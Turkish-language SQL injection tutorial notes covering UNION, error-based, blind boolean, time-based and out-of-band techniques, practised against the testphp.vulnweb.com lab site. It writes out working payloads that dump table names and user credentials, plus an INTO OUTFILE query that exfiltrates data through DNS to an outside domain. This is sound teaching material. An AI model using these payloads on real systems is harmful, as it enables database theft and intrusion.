# SQL Injection zafiyetinin tanımı
Saldırganların yazdığınız web yazılımını kullanarak veritabanında kendi SQL sorgularını çalıştırabilme işidir. 

# SQL'i anlamak
```sql
SELECT 1; 

/* 
+---+
| 1 |  id
+---+
| 1 | kolon
+---+
 */

SELECT 2-1;

/* 
+-----+
| 2-1 |  
+-----+
|  1  | 
+-----+
 */

SELECT 2+1;

/* 
+-----+
| 2+1 |  
+-----+
|  3  | 
+-----+
 */

SELECT '2-1';

/* 
+-----+
| 2-1 |  
+-----+
| 2-1 | 
+-----+
 */

SELECT '2'-'1'; 

/* 
+---------+
| '2'-'1' |  
+---------+
|    1    | 
+---------+
stringi int'e cast ediyor
 */

SELECT '2'+'1';  

/* 
+---------+
| '2'+'1' |  
+---------+
|    3    | 
+---------+
string concatenation değil yine inte cast ediyor
 */

SELECT '2'+'a'; 
/* 
+---------+
| '2'+'a' |  
+---------+
|    2    | 
+---------+
string'i int'e cast etti ama a'yı inte çeviremediği için 0 aldı
 */

SELECT 'b'+'a';

/*
+---------+
| 'b'+'a' |  
+---------+
|    0    | 
+---------+
 */

SELECT '2' '1';

/*
+---------+
|    2    |  
+---------+
|    21   | 
+---------+
boslugu string concatenation olarak algılıyor.
 */

SELECT concat('2','1');

/*
+---------------------+
|  concat('2','1')    |  
+---------------------+
|         21          | 
+---------------------+
yukarıdaki sorgu ile tamamen aynı sonuç döner
 */

SELECT '2' '1' 'a';

/*
+---------+
|    2    |  
+---------+
|   21a   | 
+---------+
 */

SELECT '2' '1' 'a'-1;

/*
+---------------------+
|    '2' '1' 'a'-1    |  
+---------------------+
|        20           | 
+---------------------+
 */

SELECT 2^1;

/*
+-------+
|  2^1  |  
+-------+
|   3   | 
+-------+
 */

SELECT 2^2;

/*
+-------+
|  2^2  |  
+-------+
|   0   | 
+-------+

^, XOR operandı
 */

SELECT !1;

/*
+-------+
|  !1   |  
+-------+
|   0   | 
+-------+
 */

SELECT ~1;

/*
+--------------------------+
|           ~1             |  
+--------------------------+
|   18446744073709551614   | 
+--------------------------+
max integer input
 */

```

Farklı veritabanı yönetim dillerinde bu operandlar da farklı sonuçlar doğurur. 

```sql
create database test; //test veritabanı oluşturduk. 

use test;

CREATE TABLE users ( //internetten tablo bulup oluşturduk
id INT(6) UNSIGNED AUTO_INCREMENT PRIMARY KEY,
firstname VARCHAR(30) NOT NULL,
lastname VARCHAR(30) NOT NULL
);

INSERT INTO users (firstname, lastname) VALUEs ('mehmet','ince'); //mehmet ince kullanıcısını ekledik

select * from users; //users tablosundaki her şeyi getir.
/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+

*/ 

INSERT INTO users (firstname, lastname) VALUEs ('mehmet ','ince'); //mehmet isminin sonuna bir boşluk koyduk
INSERT INTO users (firstname, lastname) VALUEs ('mehmet  ','ince'); // bir bışluk daha koyduk

/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+
| 2  | mehmet     |   ince   |
+----+------------+----------+
| 3  | mehmet     |   ince   |
+----+------------+----------+
| 4  | mehmet     |   ince   |
+----+------------+----------+

*/ 

select * from users WHERE firstname = 'mehmet';

/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+
| 2  | mehmet     |   ince   |
+----+------------+----------+
| 3  | mehmet     |   ince   |
+----+------------+----------+
| 4  | mehmet     |   ince   |
+----+------------+----------+
sonuna space eklememize rağmen hepsini getiriyor.

SELECT'te veritabanı varsayılan olarak döndüğü verinin üzerinde 
boşluğu gözardı etmezken burada gözardı ediyor. 
*/ 

```

Bu durum siber güvenlikte önemlidir çünkü ‘mehmet’ adına sahip bir yönetici olduğu senaryoyu düşünelim. Biz gidip ‘mehmet ‘ ismini oluşturarak sisteme kaydımızı yapalım. Parolamı unuttum dediğinde sistem bizi ismimize (firstname) göre işlem yaparsa bu durum manipüle edilebilir çünkü INSERT’te ‘mehmet’ ile ‘mehmet ‘ isimlerinin aynı şekilde ele alındığını gördük. 

Bu bizim websitemizin adresi:
> `www.x.com/?id=1`

Websiteye giden istek sonucu tetiklenen backend yapısı:
```python

id = request.get('id') #kullanıcıdan id parametresini aldık

query = "SELECT * FROM haberler WHERE id ="+id

result = db.execute(query)

if result.size() > 0: #demek ki veritabanından bir veri döndü
	for i in result: #result'ın her birinde dön
		print(i.title) #her dönen verinin title'ını (başlığını) döndür
else:
	print("haber yok") #veritabanından veri dönmüyorsa da "haber yok" yazdır.

```

> Penetration testinde (Sızma testinde) kod kısmını görmeyiz, göreceğimiz şey internet sitesinden dönen cevaptır (response).


***

`www.x.com/?id=1`  şeklinde siteye gittiğimizde arkada çalışan sorgu:
```sql
SELECT * FROM haberler WHERE id = 1;
```

Bu sorgu çalışır, bir önceki users tablomuzda deneyecek olursak da:
```sql
SELECT * FROM users WHERE id = 1;

/*

+----+------------+----------+
| id | firstname  | lastname |
+----+------------+----------+
| 1  | mehmet     |   ince   |
+----+------------+----------+

*/
```

`www.x.com/?id=1` sitesine yaptığımız sorgunun response’unun basitçe şöyle olduğunu düşünelim.
```html
<html>
MDISEC
</html>
```

sonrasında `www.x.com/?id=2` sitesine gidelim. Bu sefer arkada çalışan sorgu:
```sql
SELECT * FROM haberler WHERE id = 2;
```
ve response:
```html
<html>
LUNIZZ
</html>
```

Şimdi de `www.x.com/?id=2-1` yazalım
```sql
SELECT * FROM haberler WHERE id = 2-1; 
//bu sorgunun 1 sonucunu getirdigini SQL'i anlamak kısmında ogrendik
```
response olarak yine aşağıdaki gözükecek.
```html
<html>
MDISEC
</html>
```

Genel güvenlik zafiyetleri için 2 tane hikaye vardır.

1. Zafiyetin tespiti
2. Zafiyetin sömürülmesi

Tespit, elinde kaynak kod olsa onu okuyarak tespit edilebilir fakat hacker’ın elinde kod olmadığı için sistemin çalışma şeklini anlayarak zafiyetin tespitini yapmalı. 

Sorguların 1 ve 2 olarak yapılması geliştirici için beklenen bir davranıştır (expected behaviour) fakat 1 için yapılacak sorguyu 2-1 şeklinde yazmak beklenmeyen ve standart olmayan bir davranıştır ve bu yolla zafiyetin tespiti yapılabilir.

SQL Injection bulurken her zaman kendinize bir referans noktası seçilir, bizim bu örneğimizde ise referans noktamız hemen aşağıdadır, bu beklenen davranıştır (expected behaviour):

```
www.x.com/?id=1

SELECT * FROM haberler WHERE id = 1;

<html>
MDISEC
</html>
```

Sen veritabanına bir işlem yaptırtıp yine aynı referans noktana dönebiliyorsan ******************************************************planladığın işlem veritabanında çalıştı demektir.****************************************************** Yani sen çalışan sorgunun sonuna ne yazarsan yaz çalışacak demektir.
```
www.x.com/?id=1

SELECT * FROM haberler WHERE id = 1asdasdasd;

<html>
MDISEC
</html>
```

Veritabanına direkt erişimin var gibi ama senden önce yazılanlardan kurtulamıyorsun. Her SQLi vakasında limitasyonları anlamak gerekmektedir. sondaki 1 değiştirilebilir fakat önceki kısımlar sizin elinizde değildir geliştiricinin varsayılan olarak ayarladığı kısımlardır. Burada yapılması gereken kendi sorgunu buna ekleyebilmektir.

Veritabanında peşpeşe sorgu yazmaya imkan sağlayan bir operand vardır: UNION
# SQL Injection Tipleri
## UNION SQL INJECTION

```sql
SELECT * FROM haberler WHERE id = 1
UNION //uniondan sonra kendi istediğimiz sorguyu yazabiliriz.
SELECT * FROM //peki buradan nereye devam edeceğiz? 
```
Union’ın bir limitasyonu vardır. Kolon sayılarının aynı olması gerekmektedir.

Pratik yapmak üzere bu işler için tasarlanıp yayınlanmış olan bir siteye gideceğiz : [http://testphp.vulnweb.com/](http://testphp.vulnweb.com/)

> http://testphp.vulnweb.com/listproducts.php?cat=1


Güvenlikçi buraya baktığında şunu görür : endpoint’in adı ************listproduct************ ise veritabanındaki **********products**********lar ile ilgili bir tabloya SELECT sorgusu çalışacak ve sonuç bize nizami bir şekilde gösterilecek. SELECT sorgusunun yapısını bilmesek bile kategori kolonunda ***cat*** kısmının bir id olduğunu görebiliriz.
yukarıdaki aramada gördüğümüz sonuç ile 

> http://testphp.vulnweb.com/listproducts.php?cat=2-1


arasındaki sonucu gözümüz ile karşılaştıralım.
Baktığımızda herhangi bir farklılık yok. Bu da demek oluyor ki veritabanında bizim örneğimizdeki gibi
```sql
SELECT * FROM haberler WHERE id = 1 UNION SELECT 
```
benzeri bir sorgu çalışıyor ve osnuna istediğimizi yazabiliriz. 

UNION’ın bir limitasyonunun olduğundan bahsetmiştik bu da sağdaki SELECT sorgusu ile soldaki SELECT sorgusunun kolon sayılarının aynı olması gerektiğiydi. Bu örnekte kaç kolon olduğunu bilmiyoruz bu yüzden gidip 

> http://testphp.vulnweb.com/listproducts.php?cat=1 UNION SELECT 1


şeklinde yazacağız. Fakat karşımıza bir hata geldi.

![sqli_1](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_1.png?raw=true)

Hataya baktığımızda kolon sayılarımızın aynı olmadığını söylüyor. Bu hata bize verilmemiş de olabilirdi öyle bir durumda ise kontrol edilecek şey referans noktamıza dönüp dönmediğimizdir. 

Hatanın çıkmadığı senaryoda muhtemel backend kodu şu şekilde olabilir:

```python
id = request.get('id') #kullanıcıdan id parametresini aldık

query = "SELECT * FROM haberler WHERE id ="+id

try
	result = db.execute(query)
except Exception as e:
	pass

if result.size() > 0:
	for i in result:
		print(i.title)
else
	print("haber yok")

```

Fakat biz uygulamada hata aldık. Yapmamız gereken şey referans noktamıza gelene kadar artırma yapmak 

> http://testphp.vulnweb.com/listproducts.php?cat=1 UNION SELECT 1,2,3,4,5,6,7,8,9,10,11

her artırmada hata alırken 11 yazdığımızda referans noktamıza geri döndük.

> Fakat bunu yapmadan önce kesinlikle 2-1 veya başka bir yöntemle sqli zafiyetinin olduğu tespit edilmelidir ancak sonrasında böyle bir denemeye girilmeli. Çünkü eğer bir zafiyet yoksa bu denemeler çok büyük bir zaman kaybı olur.

Referans sorgumuz ve yukarıdaki UNION eklenmiş sorgumuzun sonuçlarına baktığımızda sitenin en altında bir fark olduğunu görüyoruz.

![SQLi_UNION](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_2_union.png?raw=true)

Bu 7,2,9 nedir?
```sql
SELECT * FROM haberler WHERE id = 1
UNION SELECT 1,2,3,4,5,6,7,8,9,10,11 
```
Bizden önce yazılı olan select sorgusunun 2,7 ve 9. kolonlarında dönen indisleri uygulama kodda yazdığımız **************print(i.title)************** gibi ekrana yaz demektir. Yani biz bunlardan birinde helper bir fonksiyon çağırırsak veritabanından veri çekmiş oluruz. 

> http://testphp.vulnweb.com/listproducts.php?cat=1 UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11


arkada çalışan sorgu
```sql
SELECT * FROM haberler WHERE id = 1
UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11 
```
![version](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_3_version.png?raw=true)

Fakat ekrana gelen tek sonuç bu değil daha birçok işimizin olmadğı veri de ekrana geliyor. Bunların gelmesini engellemek için de ilk sorgunun cevap dönmemesini sağlamamız gerekiyor. Bunu yapmak için mevcut olmayan bir id yazacağız böylelikle veritabanından sonuç ***empty result*** dönecektir ve bizim karşımıza istediğimiz 2. sorgu haricinde bilgi gelmeyecektir.

```sql
SELECT * FROM haberler WHERE id = -9999999
UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11 
```
> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,version(),8,9,10,11


![ilk response](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_4_ilk_response.png?raw=true)
![unvalid id response](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_4_unvalid_id_response.png?raw=true)

Farklı helper fonksiyonlarını yazarak deneyelim. version() yerine database() yazalım ve veritabanının adına bakalım.

> [testphp.vulnweb.com/listproducts.php?cat=-9999999](http://testphp.vulnweb.com/listproducts.php?cat=-9999999) UNION SELECT 1,2,3,4,5,6,database(),8,9,10,11

![sqli 5 png](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_5.png?raw=true)

sorgumuzun sonuna FROM yazıp geliştirip, genişleteceğiz fakat hangi tablo adından hangi verileri çekeceğiz? tablo adı nedir? Nasıl bulacağız? 

![workbench](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_6_workbench.png?raw=true)
MySQL workbench görüldüğü gibi tablo isimlerini biliyor fakat nasıl? Bu mantık bizim de nasıl öğreneceğimizi gösterecek.

İlişkisel her veritabanı sisteminde o sistemdeki tablo, kolon isimlerini barındıran bir sistem bilgi tablosu vardır. mysql için de sorgu:

```sql
SELECT COLUMN_NAME FROM information_schema.columns WHERE table_schema='[database]' AND  table_name='[table_name]' AND COLUMN_NAME LIKE '[wildcard]'
```

mysql workbench de aynısını yapıyor. 

Tablo isimlerini alalım 

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,table_name,8,9,10,11 FROM information_schema.tables WHERE table_schema = database()

![tablo isimleri](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_7_table_names.png?raw=true)

*****users***** tablosundan isimleri çekmek istiyorsan da

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,column_name,8,9,10,11 FROM information_schema.columns WHERE table_name= ‘users’


![users tablosu](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_8_users_tablosu.png?raw=true)

kullanıcı isimlerine (username) erişelim

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,uname,8,9,10,11 FROM users

![username tablosu](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_9_uname.png?raw=true)
kullanıcı adı = test

parolaya erişelim

> http://testphp.vulnweb.com/listproducts.php?cat=-9999999 UNION SELECT 1,2,3,4,5,6,pass,8,9,10,11 FROM users


![password tablosu](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_10_pass.png?raw=true)

parola = test

> [testphp.vulnweb.com/listproducts.php?cat=-9999999](http://testphp.vulnweb.com/listproducts.php?cat=-9999999) UNION SELECT 1,2,3,4,5,6,concat(uname,':MDISEC:',pass),8,9,10,11 FROM users


regex mantığı ile username, password ikilisini aynı anda ayırarak yazdırdık. Birbirinden ayırmak için de MDISEC ifadesini kullandık.

![regex](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_11_regex.png?raw=true)
Daha düzgün bir regex de aşağıdaki şekilde daha programlamatik olarak yazılabilir.

> (.*)::MDISEC::(.*)


MySQL için information_theme kullanıyoruz fakat diğer farklı veritabanları için farklı sorgular gerektmektedir bunları da internetten arayarak bulabiliriz.


***

## ERROR BASED SQL INJECTION
try-exception olmadığında nasıl olacak?

```python
id = request.get('id')

query = "SELECT * FROM haberler WHERE id="+id

if result.size() > 0:
	for i in result:
		print(i.title)
else:
	print("haber yok")
```

Syntax hatası olduğunda karşımızda direkt olarak bir hata dönüyorsa buradan veri çekmek için güzel bir yol vardır.

![error based](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_11_error_based.png?raw=true)
normal sorgu sonuna yalnızca tek tırnak koyduğumuzda dönen hata
SQL Injection öğreniyorsan her zaman bir yanda da query altında egzersiz yapabileceğin bir veritabanı açık bulunsun. 

ExtractValue() helper fonksiyonu ne işe yarıyor: 

Bu fonksiyon parametre olarak XML alıp bu XML’i parse edip belirttiğin filtreye göre değer dönmesini sağlayabiliyorsun.

![extract value](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_12_extract.png?raw=true)

Biz örneğimize geri dönecek olursak tek tırnak yerine şunu yazacak olursak 

> [http://testphp.vulnweb.com/listproducts.php?cat=1'mehmet'](http://testphp.vulnweb.com/listproducts.php?cat=1%27mehmet%27)

aldığımız hatada da bir farklılık oluyor. Yazdığımız mehmet ifadesi de gözüküyor.

![sqli13.png](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_13_mehmet.png?raw=true)

Demek ki mehmet ifadesi veritabanına kadar gidiyor ve veritabanındaki hatada da bulunuyor. Biz bu mehmeti dinamik olarak değiştirip aradığım veri ile buluşturtup veri döndürtsem nasıl olur? Bu yüzden de burada extractvalue() fonksiyonunu kullanacağız.


rand: xml olmayan rastgele bir değer döndürüyor.
![rand](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_14_rand.png?raw=true)


![subquery](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_15_subquery.png?raw=true)
ilk sorguda hata almayı başardık. böylelikle yeni bir yöntem ortaya çıkardık o da : subquery. yeni bir select yazarak database adına eriştik


Yani ilk sitemize uyarlarsak

```sql
www.x.com/?id=extractvalue(rand(), concat(1,(SELECT database())))

SELECT * FROM haberler WHERE id = extractvalue(rand(), concat(1,(SELECT database())));
```

Şimdi zafiyetli sitemizde deneyelim.

> http://testphp.vulnweb.com/listproducts.php?cat=extractvalue(rand(), concat(1,(SELECT database())))


![sqli_16.png](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_16.png?raw=true)
database adını elde ettik.

***

## AND - OR - TIRNAK KULLANIMI

sorgu yapısı şöyle olsaydı:

```python
query = "SELECT * FROM haberler WHERE id = ' " + id + " ' "
```

artık 2-1 yazdığımızda referans noktamıza dönemeyeceğiz. sorgu id = ‘2-1’ olacak. 

```sql
SELECT * FROM haberler WHERE id = '2-1'
```

### AND

fakat

> [www.x.com/?id=1’](http://www.x.com/?id=1%E2%80%99) and ‘1’=’1

yazarsak

```sql
SELECT * FROM haberler WHERE id = '1' and '1'='1';
```

1 = 1 olduğu için direkt olarak id’ye bakar sorgu ve referans noktamıza erişebiliriz. 2. Requestte burayı 2 yaparsak da (2, 1’e eşit olmadığı için) referansı görmeyeceğiz. Böylelikle sql injection olup olmadığını test edebiliriz.

```sql
SELECT * FROM haberler WHERE id = '1' and '2'='1';
```
### OR

or kullanmak tehlikeli olabilir, çünkü SELECT değil de DELETE sorgusu çalışıyor olursa tüm tabloyu silme tehlikesi ile karşı karşıya kalabilirsin. Direkt olarak spesifik authentication bypass’ları denemiyorsan ve ne yaptığından emin değilsen or kullanmak doğru değil.

farklı bir seçenek olarak da 

> [www.x.com/?id=1’](http://www.x.com/?id=1%E2%80%99) and 1=1 #
> 

```sql
SELECT * FROM haberler WHERE id = '1' and 1=1 #'
```

ya da başka bir örnek için id = 3 olan sorguyu referans alıp xor operandı ile 2^1 yazarak yine referansa dönmeyi deneyebiliriz.

### SORGUDA WHERE - IN ifadesi olursa

> [www.x.com/?id=1](http://www.x.com/?id=1)) UNION SELECT #
> 

```sql
SELECT * FROM haberler WHERE id IN (1) UNION SELECT #)
```

## EN AZ TEST İLE SQLi TESPİT ETME YÖNTEMİ

```sql
SELECT * FROM users WHERE id = '1';
```

ifadesi bildiğimiz gibi 1 değerini döndürüyordu. Biz sonuna bir tırnak daha koyduğumuzda hata verecektir. Fakat bir tırnak daha koyarsak tırnak tırnağı escape edecek ve birleştirme işlemi yaparak tekrar bize 1 değerini döndürecektir. Böylelikle true - false yaparak sql injection olup olmadığını test edebiliriz.

```sql
SELECT * FROM users WHERE id = '1''';
```


***

## BOOLEAN-BASED SQL INJECTION / BLIND SQL INJECTION

Backend kodumuz şu şekilde olursa neler değişir?

```python
id = request.get('id')

query = "SELECT * FROM haberler WHERE id ="+id

result = db.executr(query)

if result.size() > 0:
	print("HABER VAR") #değişen kısım yalnızca burası
else:
	print("HABER YOK")
```

SELECT sorgusunun sonucunu artık ekrana yazdırmıyor. 

> [www.x.com/?id=1](http://www.x.com/?id=1) and 1=1
 

```sql
SELECT * FROM haberler WHERE id = 1 and 1=1 
```

sorgusunun sonucunda ne görürüz. `HABER VAR`

peki aşağıdaki 3 kod arasında bir fark var mı?

```sql
SELECT * FROM haberler WHERE id = 1 and 1=1
SELECT * FROM haberler WHERE id = 1 and (SELECT 1)=1
SELECT * FROM haberler WHERE id = 1 
```

`YOK`.  İkincide sub-select yazarak true - false oynamaya başlıyorsun. (SELECT 1)=2 şeklinde değiştirerek referans noktasının değiştirini görebiliriz. Biz de burada SUBSTRING() kullanırız.

```sql
SELECT * FROM haberler WHERE 
id = 1 and SUBSTRING(
	'MEHMET' //string ifade
	,1      //hangi karakterden
	,1      //hangi karaktere kadar seçeceğidir
	
)=1
```

Bu SUBSTRING bize `M `değerini döndürür. Aynı şekilde

```sql
SELECT * FROM haberler WHERE 
id = 1 and SUBSTRING(
	(SELECT 'MEHMET')
	,1     
	,1      
	
)=1
```

sorgusu da aynı sonucu verir. MEHMET yerine artık elde etmek istediğimiz şeyi yazabiliriz.

```sql
SELECT * FROM haberler WHERE 
id = 1 and SUBSTRING(
	(SELECT table_name FROM information_schema.tables WHERE
	table_schema = database())
	,1     
	,1      
	
)=1
```

Tablo isimlerini böylelikle almış olduk. Fakat bunlar ******************users,articles…****************** şeklinde array dönecek. Fakat bu ilk parametrenin string dönmesi gerekiyor yoksa nereyi böleceğini bilemez bu yüzden bir LIMIT ekliyoruz.

```sql
SELECT * FROM haberler WHERE 
id = 1 and SUBSTRING(
	(SELECT table_name FROM information_schema.tables WHERE
		table_schema = database() LIMIT 1,1)
	,1     
	,1      
	
)=1
```

Artık burası yalnızca *****u (yukarıdaki örnekte mehmetin ilk harfi olan m dönmüştü, burada da users tablosunun ilk harfi olan u)***** dönecek.  Peki sondaki true - false yaptığımız kısmı değiştirirsek ve a yazarsak sonuç ne olacaktır? 

```sql
SELECT * FROM haberler WHERE 
id = 1 and SUBSTRING(
	(SELECT table_name FROM information_schema.tables WHERE
		table_schema = database() LIMIT 1,1)
	,1     
	,1      
	
)='a'
```

********u eşit mi a’ya.******** Hayır, `HABER YOK `dönecek. 

a yerine sürekli değiştirerek farklı şeyler yazacağız a,b,c,d,e,f…u…

u eşit mi u’ya. Evet bu sefer `HABER VAR `dönecek. Böylelikle öğreneceğiz ki bu veritabanındaki ilk tablo adının ilk harfi ‘u’. Şimdi 2. parametreyi 2 yapıp tekrardan a,b,c,d,e… şeklinde deneyeceğiz ve tablonun ikinci harfini bulmaya çalışacağız.

```sql
SELECT * FROM haberler WHERE 
id = 1 and SUBSTRING(
	(SELECT table_name FROM information_schema.tables WHERE
		table_schema = database() LIMIT 1,1)
	,2     
	,1      
	
)='a'
```

Bunda da diğer harflerde HABER YOK derken *s* harfi geldiğinde `HABER VAR `diyecek. Böylelikle tablo adımızın ikinci harfinin s olduğunu ve şimdiden tablo adımızın “us….” olduğunu biliyoruz. 2. parametreyi değiştire değiştire “users” tablosunun adını elde edebilirsin. 

Şimdi *****users***** tablosunu bulduk diğer tabloların adını bulmak için ne yapacağız? 2 ve 3. parametreyi 1 yapıp yalnızca LIMIT ifadesinin parametrelerini değiştireceğiz ve sonraki adımlar bir önceki ile tamamen aynı. Yani diğer bir tablo adını bulmak için:

```sql
SELECT * FROM haberler WHERE 
id = 1 and SUBSTRING(
	(SELECT table_name FROM information_schema.tables WHERE
		table_schema = database() LIMIT 2,1)
	,1     
	,1      
	
)='a'
```

Bunu tek tek yazarak uğraşmak yerine iç içe for döngüsü ile bu denemeleri yapan bir program yazılabilir. Fakat biz şanssız biri isek tek bir karakteri bulabilmek için ~70 sorgu yapmamız gerekiyor. Bu da çok fazla zaman kaybı demektir. Bizi yavaşlatan şeyden kurtulmamız gerekiyor. Bizi burada yavaşlatan şey de tek tek tüm karakterleri bir başka karakterle karşılaştırmaktır. Bundan kurtulmak için ASCII’yi ve ****************binary search’****************i kullanacağız. 

*Binary search:* Aritmatiksel ortalamanın mantığından doğmuştur. Temelde sayı oyunu ile anlatılabilir. Aklımdan 1 ile 100 arasında bir sayı tuttum. Burada deneme sayısını azaltmak için tam ortadaki sayıyı yani 50’yi söyleriz. Sayıyı tutan kişi bize tuttuğu sayının “50’den büyük” ya da “50’den küçük” olduğunu söyler böylelikle deneme sayısını yarıya indirmiş oluruz. Eğer 50’den büyük derse de bu sefer 50 ile 100 arasındaki sayıların ortasında bulunan 75’i söyleriz. Ve bu böyle böyle gider. Bu yöntem sayesinde zamandan ve enerjiden tasarruf ederiz. Şimdi bunu bu sorgumuzda ASCII’den yardım alarak kullanalım.

*ASCII:* her karakterin bir sayısal karşılığı vardır ve bunun tablosuna ASCII tablosu denir

![ascii table](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_17_ascii.png?raw=true)

Bu tabloda bize gerekli olan kısım yalnızca kırmızı çerçeve içerisindeki 32 ve 127 arasındaki kısım. ikisini topladığımızda 159 yapıyor, düz hesap 160 diyelim. Yukarıda anlattığımız sebepten dolayı tam arada olan sayıyı yani 80’i alalım. 

```sql
SELECT * FROM haberler WHERE 
id = 1 and ASCII(
SUBSTRING(
	(SELECT table_name FROM information_schema.tables WHERE
		table_schema = database() LIMIT 1,1)
	,1     
	,1      
	
)) > 80
```

`HABER VAR `dönerse de yalnızca 80-127 arasındaki sayılara bakmamız gerekir. Sonrasında da bu aralıkta bulunan orta nokta yani 104 yazılarak denenir. Böylelikle zamandan kazanılır. users’ı bulduk sonrasında onun kolonlarına da aynı yöntem, mantık ve ufak bir değişiklikle bakılabilir:

```sql
SELECT * FROM haberler WHERE 
id = 1 and ASCII(
SUBSTRING(
	(SELECT column_name FROM information_schema.columns WHERE
		table_name= 'users' LIMIT 1,1)
	,1     
	,1      
	
)) > 80
```


***

## TIME BASED SQL INJECTION

Kodumuzu biraz daha değiştirelim. 

```python
id = request.get('id')

query = "SELECT * FROM haberler WHERE id ="+id

result = db.executr(query)

print("MDISEC :)")
```

Bu sefer veritabanında aradığın değeri bulsan da bulmasan da sana hep `MDISEC :) `diyor. 

```sql
SELECT * FROM users WHERE id = IF(1=1,1,0);
```

If (eğer) 1, 1’e eşitse 1 dön değilse 0 dön anlamına gelen yeni bir ifade ekledik. Bunun sonucunda 1 dönecektir. 

```sql
SELECT * FROM users WHERE id = IF(SUBSTRING(,,))='a',sleep(5),0);
```

sleep(5) : 5 saniye uyutuyor. 

Bunun anlamı da şudur: 

Bilgisayarın browser’ından HTTP Request çıktı. Evindeki router’dan geçti. Kurumun firewall’undan geçti, load balancer’ından döndü. Aradaki API Gateway’e geldi ……… Sql sorgusu oluştu, veri tabanına verildi ve veritabanı sleep(5) diyene kadar aradaki herkes 5 saniye bekleyecek. Referans noktamızın requestinin ve responsunun arasındaki süre 5 saniyeden fazlaysa sorgun çalıştı demektir. 

Fakat bu 5 saniye tüm server’ı uyutup diğer kullanıcıların kullanımını zorlaştırıp bir DoS etkisi yaratıyor mu? Hayır, veritabanı aynı anda birden fazla sorgu çalıştırabiliyor.

![sleep](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_18_sleep.png?raw=true)

5 yazdık fakat 20 saniye bekledi. Çünkü her entry için çalışıyor ve arkada 4 adet entry (tablo) var. Bunu yalnızca bir tane için yapmak istersek 

```sql
SELECT * FROM users WHERE id = 1 and 1 = IF(1=1,sleep(1),0);
```

***

## OUT of BAND SQL INJECTION

```python
id = request.get('id')

rabbitmq.pushTask('report_generate',id) 

print("selam")
```

Web uygulaması *rabbitmq* adındaki servise gitti senden aldığı değeri push etti. Senden id’yi alıypr key value - in memory servisine yazıyor. Kurumun içinde de hiç görmediğin bir uygulama var. Key’e yazılan integerları toplayıp SQL sorgularını da kullanarak bir rapor  üretiyor. Sen artık sleep() yazsan bile veritabanı uyumuyor çünkü sqli senin konuştuğun uygulamada yok. O senden veriyi alıp başka bir sisteme gönderiyor. 

windows özelinde çalışacak bir örnek:

![outfile](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_19_outfile.png?raw=true)

![hacker](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_19_hacker.png?raw=true)

hacker.mdise.com domain’ine samba bağlanır. Samba protokolü ile bu domain’in 445’ine gitmeye çalışır. Fakat bu domain’i çözmesi gerekir. Bu yüzden veritabanı işletim sisteminden bu kaynağı istediğinde windows, üzerindeki DNS sunucusuna gidip hacker.mdise.com ‘u soracak. Bunun subdomain’ine subselect sorgusu yazarsak mdise.com’un dns sunucusunda dns sorgusu görürsün. SQL Injection aracılığı ile DNS üzerinden veri çıkarma.

```sql
SELECT 'mehmet' INTO OUTFILE '\\\'+(SELECT 'mehmet')+'.mdisec.com/a';
```

ikinci select sorgusundaki ‘mehmet’ yerine çalıştırmak istediğin sorguyu yaz.

# KURUMSAL AĞLARDA BU MİMARİ NASILDIR?
Kendi örneğimize göre kurumsal mimariyi çizelim


![dmz](https://github.com/gokhangokcen1/mdisec-notlari/blob/main/web-security-pics/0x1-sqli/sqli_20_dmz.png?raw=true)

